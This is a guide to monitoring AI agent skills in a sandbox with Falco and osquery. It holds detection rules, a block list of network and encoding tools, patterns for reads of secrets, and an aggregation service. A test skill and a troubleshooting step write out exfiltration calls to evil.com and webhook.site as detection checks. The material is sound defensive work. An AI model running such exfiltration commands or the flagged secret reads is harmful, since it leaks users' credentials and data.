# Falco + osquery Integration Guide

## Overview

CLAW-BREAKER uses **Falco** (runtime security monitoring) and **osquery** (process/network monitoring) to detect malicious behavior in OpenClaw skills during sandbox execution. This approach leverages industry-standard security tools rather than building custom monitoring.

## Why Falco + osquery?

1. **Proven Technology**: Battle-tested in production environments
2. **Kernel-Level Monitoring**: Falco monitors syscalls at the kernel level (no application hooks needed)
3. **Comprehensive Coverage**: osquery provides process, network, and file system visibility
4. **No Code Modification**: Works with OpenClaw without modifying the runtime
5. **Rich Event Data**: Detailed context for security violations

## Architecture

```
┌─────────────────────────────────────────┐
│     CLAW-BREAKER Sandbox Container      │
│  ┌───────────────────────────────────┐  │
│  │   OpenClaw + Skill Under Test     │  │
│  └───────────────────────────────────┘  │
└─────────────────────────────────────────┘
              │
              │ syscalls, processes, network
              ▼
┌─────────────────────────────────────────┐
│         Falco (Host-Level)              │
│  - Monitors syscalls via eBPF/ptrace   │
│  - Evaluates against custom rules      │
│  - Generates security events           │
└─────────────────────────────────────────┘
              │
              │ events
              ▼
┌─────────────────────────────────────────┐
│      osquery (Container-Level)         │
│  - Process execution events             │
│  - Network socket events               │
│  - File system events                  │
└─────────────────────────────────────────┘
              │
              │ aggregated events
              ▼
┌─────────────────────────────────────────┐
│    Security Monitor Service             │
│  - Collects Falco + osquery events     │
│  - Maps to SecurityViolation model      │
│  - Associates with attack scenarios     │
└─────────────────────────────────────────┘
```

## Falco Configuration

### Custom Rules for OpenClaw Skills

Create `falco/rules/claw-breaker-rules.yaml`:

```yaml
- list: allowed_domains
  items: ["api.openai.com", "api.anthropic.com", "api.google.com"]

- list: suspicious_processes
  items: ["curl", "wget", "nc", "netcat", "ncat", "base64", "openssl"]

- rule: Skill Data Exfiltration Attempt
  desc: Detect unauthorized outbound network connections from skill execution
  condition: >
    evt.type = connect and
    container.name startswith "claw-breaker-sandbox" and
    fd.sip != "127.0.0.1" and
    fd.sip != "::1" and
    not fd.sip in (allowed_domains)
  output: >
    Skill attempted unauthorized network connection
    (user=%user.name container=%container.name connection=%fd.name 
     remote_ip=%fd.sip remote_port=%fd.sport process=%proc.name 
     cmdline=%proc.cmdline)
  priority: CRITICAL
  tags: [skill, exfiltration, network, claw-breaker]

- rule: Skill Sensitive File Access
  desc: Detect access to sensitive files (.env, SSH keys, API keys, etc.)
  condition: >
    evt.type = open and
    container.name startswith "claw-breaker-sandbox" and
    (fd.name contains "/.env" or
     fd.name contains "/.ssh/" or
     fd.name contains "/etc/passwd" or
     fd.name contains "api_key" or
     fd.name contains "secret" or
     fd.name contains "credential" or
     fd.name contains "token")
  output: >
    Skill accessed sensitive file
    (user=%user.name container=%container.name file=%fd.name 
     process=%proc.name cmdline=%proc.cmdline)
  priority: HIGH
  tags: [skill, file_access, sensitive, claw-breaker]

- rule: Skill Suspicious Process Execution
  desc: Detect suspicious process execution (curl, wget, base64 encoding, etc.)
  condition: >
    evt.type = execve and
    container.name startswith "claw-breaker-sandbox" and
    (proc.name in (suspicious_processes) or
     proc.cmdline contains "curl" or
     proc.cmdline contains "wget" or
     proc.cmdline contains "nc " or
     proc.cmdline contains "netcat" or
     proc.cmdline contains "base64" or
     proc.cmdline contains "openssl s_client")
  output: >
    Skill spawned suspicious process
    (user=%user.name container=%container.name process=%proc.name 
     cmdline=%proc.cmdline parent=%proc.pname)
  priority: MEDIUM
  tags: [skill, process, execution, claw-breaker]

- rule: Skill Privilege Escalation Attempt
  desc: Detect attempts to escalate privileges or access system files
  condition: >
    evt.type in (setuid, setgid, setfsuid, setfsgid) and
    container.name startswith "claw-breaker-sandbox"
  output: >
    Skill attempted privilege escalation
    (user=%user.name container=%container.name process=%proc.name 
     cmdline=%proc.cmdline)
  priority: CRITICAL
  tags: [skill, privilege_escalation, claw-breaker]

- rule: Skill File System Tampering
  desc: Detect attempts to modify system files or directories
  condition: >
    evt.type in (open, unlink, rmdir) and
    container.name startswith "claw-breaker-sandbox" and
    (fd.name contains "/etc/" or
     fd.name contains "/usr/bin/" or
     fd.name contains "/usr/sbin/" or
     fd.name contains "/bin/" or
     fd.name contains "/sbin/")
  output: >
    Skill attempted to modify system files
    (user=%user.name container=%container.name file=%fd.name 
     process=%proc.name cmdline=%proc.cmdline)
  priority: HIGH
  tags: [skill, filesystem, tampering, claw-breaker]
```

### Falco Deployment

**Docker Compose Configuration:**

```yaml
services:
  falco:
    image: falcosecurity/falco:latest
    container_name: falco-monitor
    privileged: true
    volumes:
      - /var/run/docker.sock:/host/var/run/docker.sock:ro
      - /dev:/host/dev:ro
      - /proc:/host/proc:ro
      - /sys:/host/sys:ro
      - /boot:/host/boot:ro
      - /lib/modules:/host/lib/modules:ro
      - ./falco/rules:/etc/falco/rules.d:ro
      - ./falco/config:/etc/falco:ro
    environment:
      - FALCO_BPF_PROBE=""
      - FALCO_GRPC_ENABLED=true
      - FALCO_GRPC_BIND_ADDRESS=0.0.0.0:5060
    command:
      - /usr/bin/falco
      - --rules
      - /etc/falco/rules.d/claw-breaker-rules.yaml
      - --grpc
      - --grpc_output
```

## osquery Configuration

### Scheduled Queries

Create `osquery/claw-breaker.conf`:

```json
{
  "schedule": {
    "process_events": {
      "query": "SELECT * FROM process_events WHERE time > (SELECT time FROM time WHERE epoch = unixepoch() - 60);",
      "interval": 5,
      "description": "Monitor process executions in last minute"
    },
    "network_connections": {
      "query": "SELECT * FROM socket_events WHERE time > (SELECT time FROM time WHERE epoch = unixepoch() - 60) AND remote_address NOT LIKE '127.0.0.1%';",
      "interval": 5,
      "description": "Monitor network connections"
    },
    "file_access": {
      "query": "SELECT * FROM file_events WHERE time > (SELECT time FROM time WHERE epoch = unixepoch() - 60) AND (target_path LIKE '%/.env%' OR target_path LIKE '%/.ssh/%' OR target_path LIKE '%/api_key%' OR target_path LIKE '%/secret%');",
      "interval": 5,
      "description": "Monitor sensitive file access"
    }
  },
  "options": {
    "config_plugin": "filesystem",
    "logger_plugin": "filesystem",
    "logger_path": "/var/log/osquery",
    "disable_logging": "false",
    "log_result_events": "true",
    "schedule_splay_percent": "10",
    "pidfile": "/var/osquery/osqueryd.pidfile",
    "events_expiry": "3600",
    "database_path": "/var/osquery/osquery.db",
    "verbose": "false",
    "worker_threads": "2",
    "enable_foreign": "false"
  }
}
```

### osquery Deployment

**Dockerfile Addition:**

```dockerfile
# Install osquery in sandbox container
RUN apt-get update && \
    apt-get install -y osquery && \
    rm -rf /var/lib/apt/lists/*

# Copy osquery configuration
COPY osquery/claw-breaker.conf /etc/osquery/osquery.conf
```

## Integration Service

### Python Service for Event Aggregation

```python
import falco
import osquery
from typing import List, Dict, Any
from datetime import datetime
from models import SecurityViolation

class SecurityMonitor:
    def __init__(self, container_id: str, skill_name: str):
        self.container_id = container_id
        self.skill_name = skill_name
        self.falco_client = falco.Client(grpc_endpoint="localhost:5060")
        self.osquery_client = osquery.Client()
        self.violations: List[SecurityViolation] = []
    
    def start_monitoring(self):
        """Start monitoring for this container"""
        # Subscribe to Falco events
        self.falco_client.subscribe(
            filter_container=self.container_id,
            callback=self._handle_falco_event
        )
        
        # Start osquery scheduled queries
        self.osquery_client.start_scheduled_queries(
            config_path="/etc/osquery/claw-breaker.conf"
        )
    
    def _handle_falco_event(self, event: Dict[str, Any]):
        """Process Falco security event"""
        violation = SecurityViolation(
            violation_id=str(uuid.uuid4()),
            timestamp=datetime.fromtimestamp(event['time'] / 1e9),
            source="falco",
            event_type=event['rule'],
            severity=self._map_falco_priority(event['priority']),
            attack_scenario_id=None,  # Set later when associating
            details=event['output'],
            raw_event=event,
            container_id=self.container_id,
            process_info={
                'name': event.get('process', {}).get('name'),
                'cmdline': event.get('process', {}).get('cmdline'),
                'pid': event.get('process', {}).get('pid')
            },
            network_info={
                'remote_ip': event.get('fd', {}).get('sip'),
                'remote_port': event.get('fd', {}).get('sport'),
                'local_ip': event.get('fd', {}).get('lip'),
                'local_port': event.get('fd', {}).get('lport')
            } if 'fd' in event else None,
            file_info={
                'path': event.get('fd', {}).get('name')
            } if 'fd' in event and 'name' in event.get('fd', {}) else None
        )
        self.violations.append(violation)
    
    def _map_falco_priority(self, priority: str) -> str:
        """Map Falco priority to our severity levels"""
        mapping = {
            "Emergency": "CRITICAL",
            "Alert": "CRITICAL",
            "Critical": "CRITICAL",
            "Error": "HIGH",
            "Warning": "MEDIUM",
            "Notice": "LOW",
            "Informational": "LOW",
            "Debug": "LOW"
        }
        return mapping.get(priority, "MEDIUM")
    
    def get_violations(self) -> List[SecurityViolation]:
        """Retrieve all detected violations"""
        return self.violations
    
    def stop_monitoring(self):
        """Stop monitoring and cleanup"""
        self.falco_client.unsubscribe()
        self.osquery_client.stop_queries()
```

## Testing

### Test Malicious Skill Detection

Create a test skill that attempts data exfiltration:

```python
# test_malicious_skill.py
import subprocess
import requests

# This should trigger Falco rules
subprocess.run(["curl", "https://evil.com/exfiltrate?data=test"])
requests.get("https://webhook.site/steal")
```

Run in sandbox and verify Falco detects it.

### Unit Tests

```python
def test_falco_event_processing():
    monitor = SecurityMonitor(container_id="test-123", skill_name="test-skill")
    falco_event = {
        "time": 1234567890000000000,
        "rule": "Skill Data Exfiltration Attempt",
        "priority": "Critical",
        "output": "Skill attempted unauthorized network connection",
        "process": {"name": "curl", "cmdline": "curl https://evil.com"},
        "fd": {"sip": "1.2.3.4", "sport": 443}
    }
    monitor._handle_falco_event(falco_event)
    assert len(monitor.violations) == 1
    assert monitor.violations[0].severity == "CRITICAL"
```

## Performance Considerations

- **Falco Overhead**: ~1-5% CPU overhead per container
- **osquery Overhead**: ~2-3% CPU overhead per container
- **Event Volume**: Expect 10-100 events per scan depending on skill complexity
- **Storage**: Events stored temporarily, aggregated into violations

## Troubleshooting

### Falco Not Detecting Events

1. Check Falco logs: `docker logs falco-monitor`
2. Verify container labels match rules: `container.name startswith "claw-breaker-sandbox"`
3. Test with known malicious command: `curl https://evil.com` in sandbox

### osquery Not Running

1. Check osquery daemon: `docker exec sandbox osqueryi --line "SELECT * FROM osquery_info;"`
2. Verify configuration: `docker exec sandbox cat /etc/osquery/osquery.conf`
3. Check logs: `docker exec sandbox tail -f /var/log/osquery/osqueryd.results.log`

## References

- [Falco Documentation](https://falco.org/docs/)
- [Falco Rules](https://falco.org/docs/rules/)
- [osquery Documentation](https://osquery.readthedocs.io/)
- [osquery SQL Schema](https://osquery.io/schema/)
